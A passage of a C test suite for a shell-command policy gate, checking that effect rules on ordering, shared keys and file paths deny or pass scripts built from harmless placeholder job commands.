        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 942);
  check(gate, "verify_job A && { ! revise_job A && publish_job A; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 942);
  check(gate,
        "verify_job A && { revise_job A; ! verify_job A || publish_job A; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify_job A && { false && revise_job A; publish_job A; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify_job A && { publish_job A; revise_job A; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "revise_job A; exit 0; publish_job A", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "verify_job A && { if probe; then revise_job A; else publish_job A; "
        "fi; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "verify_job A && { if probe; then revise_job A; fi; publish_job A; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 942);
  check(gate,
        "verify_job A && { if probe; then revise_job A; exit 0; fi; "
        "publish_job A; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "verify_job A && verify_job B && { revise_job A; publish_job B; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "verify_job A && verify_job B && { revise_job A; publish_job B; "
        "publish_job A; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 942);
  check(gate,
        "if probe; then revise_job A; verify_job A && publish_job A; "
        "else revise_job B; verify_job B && publish_job B; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify_job A && revise_job \"$revision\" && publish_job A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 942);
  check(gate,
        "verify_job A && verify_job B && { revise_job \"$revision\"; "
        "verify_job A && publish_job A; publish_job B; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 942);
  check(gate, "revise_job \"$revision\"; verify_job A && publish_job A",
        SG_EFFECT_NO_MATCH, 0, 0);
  amend.argument = 0;
  amend.from_end = true;
  amend.operand_prefix = (sg_effect_operand_bytes_t)OPERAND_TEXT("release=");
  amend.unresolved_prefix =
      (sg_effect_operand_bytes_t)OPERAND_TEXT("release=?");
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "verify_job A && revise_job edit release=A && publish_job A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 942);
  check(gate, "verify_job A && revise_job edit release=B && publish_job A",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify_job A && revise_job edit 'release=?' && publish_job A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 942);
  amend.argument = 1;
  amend.from_end = false;
  amend.operand_prefix = amend.unresolved_prefix =
      (sg_effect_operand_bytes_t){0};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_clause_t original = reset;
  reset = rule.first;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "verify_job A && publish_job A", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify_job A && { publish_job A; publish_job A; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 942);
  check(gate, "verify_job A && verify_job B && publish_job A && publish_job B",
        SG_EFFECT_NO_MATCH, 0, 0);
  reset = original;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  reset = rule.second;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "verify_job A && publish_job A", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify_job A && { verify_job A || publish_job A; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 942);
  check(gate, "verify_job A && verify_job A && publish_job A",
        SG_EFFECT_NO_MATCH, 0, 0);
  reset = original;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate,
        "verify_job A && { if revise_job A <config; then publish_job A; fi; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 942);
  reset = rule.second;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate,
        "verify_job A && { verify_job A <config; verify_job A && publish_job "
        "A; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  /* A skipped target never starts its self-invalidation. */
  reset = rule.first;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate,
        "verify_job A && { false && publish_job A <config; publish_job A; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  reset = original;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "verify_job A | publish_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 942);
  check(gate, "revise_job A | probe", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "revise_job A", SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_rule_t invalid = rule;
  sg_effect_clause_t wrong = reset;
  invalid.invalidator = &wrong;
  wrong.kind = SG_EFFECT_COMMAND_FILE_OPERAND;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  wrong = reset;
  wrong.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  wrong = reset;
  wrong.path = "/project/A";
  wrong.path_length = sizeof("/project/A") - 1;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  wrong = reset;
  invalid.first =
      (sg_effect_clause_t){.kind = SG_EFFECT_COMMAND, .owner_policy = target};
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check(gate, "verify_job A && revise_job A && publish_job A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 942);
  char prefix[] = "edit=";
  amend.operand_prefix =
      (sg_effect_operand_bytes_t){prefix, sizeof(prefix) - 1};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  prefix[0] = 'x';
  amend.argument = 2;
  reset.operand_model = NULL;
  check(gate, "verify_job A && revise_job edit=B && publish_job A",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify_job A && revise_job edit=A && publish_job A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 942);
  amend.argument = 1;
  amend.operand_prefix = (sg_effect_operand_bytes_t){0};
  reset = original;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_operand_model_t last_slot = amend;
  last_slot.argument = 2;
  sg_effect_clause_t later_reset = reset;
  later_reset.operand_model = &last_slot;
  sg_effect_rule_t rules[3] = {rule, rule, rule};
  rules[0].id = 943;
  rules[1].id = 944;
  rules[2].id = 945;
  rules[2].invalidator = &later_reset;
  CHECK(sg_gate_set_effect_rules(gate, rules, 3) == SG_OK);
  check(gate, "verify_job A && revise_job B A && publish_job A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 945);
  check(gate, "verify_job A && revise_job B C && publish_job A",
        SG_EFFECT_NO_MATCH, 0, 0);
  rules[0].invalidator = NULL;
  rules[1].outcome = SG_VERDICT_REVIEW;
  rules[2].invalidator = &reset;
  CHECK(sg_gate_set_effect_rules(gate, rules, 3) == SG_OK);
  check(gate, "verify_job A && revise_job A && publish_job A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 945);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 945);
  /* This builtin has no raw failure, so only setup failure can reach the
   * right-hand side. Reaching the setup point is not reaching the reset. */
  st_policy_t *setup_reset = command_policy("true A");
  const sg_effect_operand_model_t setup_model = {
      .shape_policy = setup_reset,
      .command = OPERAND_TEXT("true"),
      .argument = 1,
  };
  reset.owner_policy = setup_reset;
  reset.operand_model = &setup_model;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "verify_job A && { true A <config || publish_job A; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify_job A && { true A <config && publish_job A; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 942);
  CHECK(sg_gate_set_effect_rules(gate, NULL, 0) == SG_OK);
  st_policy_free(setup_reset);
  reset = original;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  /* On each arm that reaches its end, the effect is identity, loss A, or
   * repair A (a failed repair exits). Enumerate branch choices and verify
   * the route oracle independently of graph point order. */
  static const char *arms[] = {
      "true",         "revise_job A",           "verify_job A || exit 0",
      "revise_job B", "verify_job B || exit 0",
  };
  static const char *conditions[] = {"true", "false", "probe"};
  for (unsigned c = 0; c < 3; ++c) {
    for (unsigned left = 0; left < 5; ++left) {
      for (unsigned right = 0; right < 5; ++right) {
        char source[256];
        int n = snprintf(source, sizeof source,
                         "verify_job A && verify_job B && { if %s; then %s; "
                         "else %s; fi; publish_job A; publish_job B; }",
                         conditions[c], arms[left], arms[right]);
        CHECK(n > 0 && (size_t)n < sizeof source);
        bool unclear = (c != 1 && (left == 1 || left == 3)) ||
                       (c != 0 && (right == 1 || right == 3));
        sg_effect_result_t got = check(
            gate, source, unclear ? SG_EFFECT_UNKNOWN : SG_EFFECT_NO_MATCH,
            unclear ? SG_VERDICT_DENY : 0, unclear ? 942 : 0);
        if (unclear) {
          const shell_dep_cmd_t *owner = &graph.nodes[got.first_owner].cmd;
          CHECK(owner->token_lens[0] == sizeof("publish_job") - 1 &&
                !memcmp(owner->tokens[0], "publish_job",
                        sizeof("publish_job") - 1));
        }
      }
    }
  }
  rule.first.kind = rule.second.kind = reset.kind =
      SG_EFFECT_COMMAND_FILE_OPERAND;
  rule.join = SG_EFFECT_JOIN_FILE;
  rule.invalidator = &reset;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "verify_job ./A && publish_job /project/A", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "verify_job A && cd /project/other && publish_job A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 942);
  check(gate, "verify_job A && cd /project/other && publish_job /project/A",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "cd /project/other && verify_job A && publish_job /project/other/A",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "cd /project/other; verify_job A && publish_job /project/other/A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 942);
  check(gate, "cd ./other && verify_job A && publish_job /project/other/A",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "cd ../project/other && verify_job A && publish_job /project/other/A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 942);
  check(gate, "verify_job /project/other/A && (cd ./other && publish_job A)",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify_job A && (cd ./other) && publish_job A",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify_job /project/other/A && (cd ./other) && publish_job A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 942);
  check(gate, "verify_job A && (cd ./other && publish_job A)",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 942);
  check(gate, "verify_job A && revise_job ./A && publish_job /project/A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 942);
  check(gate, "verify_job A && revise_job /project/B && publish_job ./A",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify_job A && { revise_job \"$file\"; publish_job A; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 942);
  check(gate, "verify_job A; publish_job /project/A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 942);
  check(gate,
        "if probe; then verify_job A && publish_job /project/A; "
        "else verify_job B && publish_job ./B; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "verify_job A && { revise_job A; verify_job ./A && publish_job A; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify_job A && publish_job ../project/A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 942);
  sg_gate_free(gate);
  st_policy_free(revision);
  st_policy_free(verifier);
  st_policy_free(target);
  st_policy_free(commands);
}

static void test_shared_key_route(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("publish_job *");
  add_command_pattern(commands, "publish_job * *");
  add_command_pattern(commands, "archive_job *");
  add_command_pattern(commands, "archive_job * *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "exit 0");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "true A");
  add_command_pattern(commands, "false");
  st_policy_t *left = command_policy("publish_job *");
  add_command_pattern(left, "publish_job * *");
  st_policy_t *right = command_policy("archive_job *");
  add_command_pattern(right, "archive_job * *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_operand_model_t publish = {
      .shape_policy = left,
      .command = OPERAND_TEXT("publish_job"),
      .argument = 1,
  };
  sg_effect_operand_model_t archive = {
      .shape_policy = right,
      .command = OPERAND_TEXT("archive_job"),
      .argument = 1,
  };
  sg_effect_rule_t rule = {
      .id = 946,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE_NO_SHARED_KEY_ROUTE,
      .first = {.kind = SG_EFFECT_COMMAND_KEY,
                .owner_policy = left,
                .operand_model = &publish},
      .second = {.kind = SG_EFFECT_COMMAND_KEY,
                 .owner_policy = right,
                 .operand_model = &archive},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "publish_job A; archive_job B", SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t got = check(gate, "publish_job A; archive_job A",
                                 SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 946);
  CHECK(got.first_owner < graph.node_count);
  CHECK(graph.nodes[got.first_owner].cmd.token_lens[0] ==
        sizeof("archive_job") - 1);
  CHECK(!memcmp(graph.nodes[got.first_owner].cmd.tokens[0], "archive_job",
                sizeof("archive_job") - 1));
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 946);
  check(gate, "archive_job A; publish_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 946);
  check(gate, "archive_job A; publish_job B", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "publish_job A", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "archive_job A", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "publish_job 'release 1'; archive_job release\\ 1",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 946);
  check(gate, "publish_job A; archive_job a", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "publish_job A; archive_job ./A", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "if probe; then publish_job A; else archive_job A; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "if probe; then publish_job A; else true; fi; archive_job A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 946);
  check(gate,
        "if probe; then publish_job A; else archive_job B; fi; archive_job B",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "exit 0; publish_job A; archive_job A", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "publish_job A; exit 0; archive_job A", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "false && publish_job A; archive_job A", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "true || publish_job A; archive_job A", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "publish_job A && archive_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 946);
  check(gate, "publish_job A || archive_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 946);
  check(gate, "! publish_job A && archive_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 946);
  check(gate, "publish_job \"$left\"; archive_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 946);
  check(gate, "archive_job A; publish_job \"$left\"", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 946);
  check(gate, "publish_job A; archive_job \"$right\"", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 946);
  check(gate,
        "if probe; then publish_job \"$left\"; else archive_job \"$right\"; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_clause_t original = rule.second;
  rule.second = rule.first;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "publish_job A", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "publish_job \"$key\"", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "publish_job A; publish_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 946);
  check(gate, "if probe; then publish_job A; else publish_job A; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  rule.second = original;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  archive.argument = 0;
  archive.from_end = true;
  archive.operand_prefix = (sg_effect_operand_bytes_t)OPERAND_TEXT("key=");
  archive.unresolved_prefix = (sg_effect_operand_bytes_t)OPERAND_TEXT("key=?");
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "publish_job A; archive_job meta key=A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 946);
  check(gate, "publish_job A; archive_job meta key=B", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "publish_job A; archive_job meta 'key=?'", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 946);
  archive.argument = 1;
  archive.from_end = false;
  archive.operand_prefix = archive.unresolved_prefix =
      (sg_effect_operand_bytes_t){0};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_t *setup = command_policy("true A");
  const sg_effect_operand_model_t always = {
      .shape_policy = setup,
      .command = OPERAND_TEXT("true"),
      .argument = 1,
  };
  sg_effect_clause_t old = rule.first;
  rule.first.owner_policy = setup;
  rule.first.operand_model = &always;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "true A <config || archive_job A", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "true A <config && archive_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 946);
  rule.first = old;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(setup);
  check(gate, "publish_job A | archive_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 946);
  check(gate, "publish_job A | probe", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "probe | archive_job A", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "if probe; then publish_job A && archive_job B; "
        "else publish_job B && archive_job A; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "if probe; then publish_job A && archive_job B; "
        "else publish_job B && archive_job B; fi",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 946);
  check(gate, "publish_job A; archive_job C; publish_job B; archive_job B",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 946);
  check(gate,
        "if probe; then publish_job A; else archive_job A; fi; "
        "publish_job B; archive_job C",
        SG_EFFECT_NO_MATCH, 0, 0);
  const char *only_common = "archive_job X; publish_job B; archive_job A; "
                            "publish_job A; archive_job Y";
  sg_effect_result_t one =
      check(gate, only_common, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 946);
  CHECK(graph.nodes[one.first_owner].cmd.tokens[0] ==
        strstr(only_common, "publish_job A"));
  /* Two slots on one invocation give two labels without exceeding the
   * dependency edge budget. Only the last second slot can match across roles.
   */
  sg_effect_rule_t boundary = rule;
  sg_effect_operand_model_t boundary_slot = publish;
  boundary_slot.argument = 2;
  boundary.second.owner_policy = left;
  boundary.second.operand_model = &boundary_slot;
  CHECK(sg_gate_set_effect_rules(gate, &boundary, 1) == SG_OK);
  char high_key[1800];
  size_t end = 0;
  for (unsigned i = 0; i < 33; ++i) {
    unsigned first = 2u * i, second = first + 1u;
    if (i == 31) {
      first = 63;
      second = 62;
    }
    int appended = snprintf(high_key + end, sizeof high_key - end,
                            "publish_job K%02u K%02u; ", first, second);
    CHECK(appended > 0 && (size_t)appended < sizeof high_key - end);
    end += (size_t)appended;
  }
  /* Use key 62 to select the second role of the 32nd command (label 64),
   * and 64 to select the first role of the 33rd command (label 65). */
  const unsigned keys[] = {62, 64, 66};
  for (unsigned i = 0; i < sizeof keys / sizeof *keys; ++i) {
    int appended = i == 0 ? snprintf(high_key + end, sizeof high_key - end,
                                     "publish_job K62 K67")
                          : snprintf(high_key + end, sizeof high_key - end,
                                     "publish_job K67 K%02u", keys[i]);
    CHECK(appended > 0 && (size_t)appended < sizeof high_key - end);
    sg_effect_result_t plane =
        check(gate, high_key, i < 2 ? SG_EFFECT_UNKNOWN : SG_EFFECT_NO_MATCH,
              i < 2 ? SG_VERDICT_DENY : 0, i < 2 ? 946 : 0);
    if (i < 2)
      CHECK(graph.nodes[plane.first_owner].cmd.tokens[0] == high_key + end);
  }
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_rule_t invalid = rule;
  invalid.join = SG_EFFECT_JOIN_SCOPE;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.invalidator = &rule.first;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.second =
      (sg_effect_clause_t){.kind = SG_EFFECT_COMMAND, .owner_policy = right};
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.first.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check(gate, "publish_job A; archive_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 946);
  sg_effect_rule_t rules[3] = {rule, rule, rule};
  rules[0].id = 947;
  rules[0].outcome = SG_VERDICT_REVIEW;
  rules[1].id = 948;
  rules[2].id = 949;
  rules[2].outcome = SG_VERDICT_REVIEW;
  rules[2].action = SG_EFFECT_REQUIRE_PRIOR_SUCCESS;
  CHECK(sg_gate_set_effect_rules(gate, rules, 3) == SG_OK);
  check(gate, "archive_job A; publish_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 948);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 948);
  check(gate, "publish_job A", SG_EFFECT_UNKNOWN, SG_VERDICT_REVIEW, 949);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_operand_model_t last = archive;
  last.argument = 2;
  rules[0] = rules[1] = rules[2] = rule;
  rules[0].id = 950;
  rules[1].id = 951;
  rules[2].id = 952;
  rules[2].second.operand_model = &last;
  CHECK(sg_gate_set_effect_rules(gate, rules, 3) == SG_OK);
  check(gate, "publish_job A; archive_job B A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 952);
  check(gate, "publish_job A; archive_job B C", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  char text[] = "key=";
  archive.operand_prefix = (sg_effect_operand_bytes_t){text, sizeof(text) - 1};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  text[0] = 'x';
  archive.argument = 2;
  publish.argument = 2;
  check(gate, "publish_job A; archive_job key=A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 946);
  check(gate, "publish_job A; archive_job key=B", SG_EFFECT_NO_MATCH, 0, 0);
  archive.argument = publish.argument = 1;
  archive.operand_prefix = (sg_effect_operand_bytes_t){0};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  /* Compare the two declarations to an independent branch/key oracle.
   * Each branch either contributes one publish occurrence or no match. */
  for (unsigned l = 0; l < 3; ++l) {
    for (unsigned r = 0; r < 3; ++r) {
      for (unsigned k = 0; k < 2; ++k) {
        char source[256];
        static const char *arms[] = {"publish_job A", "publish_job B", "true"};
        int n = snprintf(source, sizeof source,
                         "if probe; then %s; else %s; fi; archive_job %c",
                         arms[l], arms[r], (int)('A' + k));
        CHECK(n > 0 && (size_t)n < sizeof source);
        bool unclear = l == k || r == k;
        check(gate, source, unclear ? SG_EFFECT_UNKNOWN : SG_EFFECT_NO_MATCH,
              unclear ? SG_VERDICT_DENY : 0, unclear ? 946 : 0);
      }
    }
  }
  /* Two slots per invocation exceed one label plane without exceeding
   * the source stage bound. Cross a later key in both operand directions. */
  rule.second = rule.first;
  sg_effect_operand_model_t other_slot = publish;
  other_slot.argument = 2;
  rule.second.operand_model = &other_slot;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  char sequence[2048];
  size_t used = 0;
  for (unsigned j = 0; j < 36; ++j) {
    int n = snprintf(sequence + used, sizeof sequence - used,
                     "publish_job K%u L%u; ", j, j);
    CHECK(n > 0 && (size_t)n < sizeof sequence - used);
    used += (size_t)n;
  }
  check(gate, sequence, SG_EFFECT_NO_MATCH, 0, 0);
  for (unsigned j = 0; j < 36; j += 5) {
    int n = snprintf(sequence + used, sizeof sequence - used,
                     "publish_job L%u K%u", j, j);
    CHECK(n > 0 && (size_t)n < sizeof sequence - used);
    check(gate, sequence, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 946);
  }
  sg_effect_rule_t file = rule;
  file.second = original;
  file.first.kind = file.second.kind = SG_EFFECT_COMMAND_FILE_OPERAND;
  file.join = SG_EFFECT_JOIN_FILE;
  CHECK(sg_gate_set_effect_rules(gate, &file, 1) == SG_OK);
  check(gate, "publish_job A; archive_job /project/A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 946);
  check(gate, "archive_job ./A; publish_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 946);
  check(gate, "publish_job A; archive_job /other/A", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "if probe; then publish_job A; else archive_job /project/A; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "publish_job A; archive_job \"$file\"", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 946);
  check(gate, "publish_job A | archive_job /project/A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 946);
  check(gate, "publish_job A | probe", SG_EFFECT_NO_MATCH, 0, 0);
  file.join = 0;
  CHECK(sg_gate_set_effect_rules(gate, &file, 1) == SG_ERR_INVALID);
  sg_effect_rule_t classes = {
      .id = 953,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE_DISJOINT_COMMAND_ROUTES,
      .first = {.kind = SG_EFFECT_COMMAND, .owner_policy = left},
      .second = {.kind = SG_EFFECT_COMMAND, .owner_policy = right},
  };
  CHECK(sg_gate_set_effect_rules(gate, &classes, 1) == SG_OK);
  check(gate, "publish_job A; archive_job B", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 953);
  check(gate, "archive_job B; publish_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 953);
  check(gate, "if probe; then publish_job A; else archive_job B; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "publish_job A; exit 0; archive_job B", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "publish_job A | archive_job B", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 953);
  check(gate, "publish_job A | probe", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "publish_job \"$subject\"; archive_job B", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 953);
  classes.second = classes.first;
  CHECK(sg_gate_set_effect_rules(gate, &classes, 1) == SG_OK);
  check(gate, "publish_job A", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "publish_job A; publish_job B", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 953);
  classes.join = SG_EFFECT_JOIN_SCOPE;
  CHECK(sg_gate_set_effect_rules(gate, &classes, 1) == SG_ERR_INVALID);
  sg_gate_free(gate);
  st_policy_free(right);
  st_policy_free(left);
  st_policy_free(commands);
}

static void test_declared_key_cleanup(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("reserve_job *");
  add_command_pattern(commands, "reserve_job * *");
  add_command_pattern(commands, "release_job *");
  add_command_pattern(commands, "release_job * *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "exit 0");
  add_command_pattern(commands, "exit 1");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "true A");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, "false *");
  st_policy_t *creator = command_policy("reserve_job *");
  add_command_pattern(creator, "reserve_job * *");
  st_policy_t *cleaner = command_policy("release_job *");
  add_command_pattern(cleaner, "release_job * *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_operand_model_t create = {
      .shape_policy = creator,
      .command = OPERAND_TEXT("reserve_job"),
      .argument = 1,
  };
  sg_effect_operand_model_t clean = {
      .shape_policy = cleaner,
      .command = OPERAND_TEXT("release_job"),
      .argument = 1,
  };
  sg_effect_rule_t rule = {
      .id = 953,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE_CLEANUP_ATTEMPT,
      .first = {.kind = SG_EFFECT_COMMAND_KEY,
                .owner_policy = creator,
                .operand_model = &create},
      .second = {.kind = SG_EFFECT_COMMAND_KEY,
                 .owner_policy = cleaner,
                 .operand_model = &clean},
  };
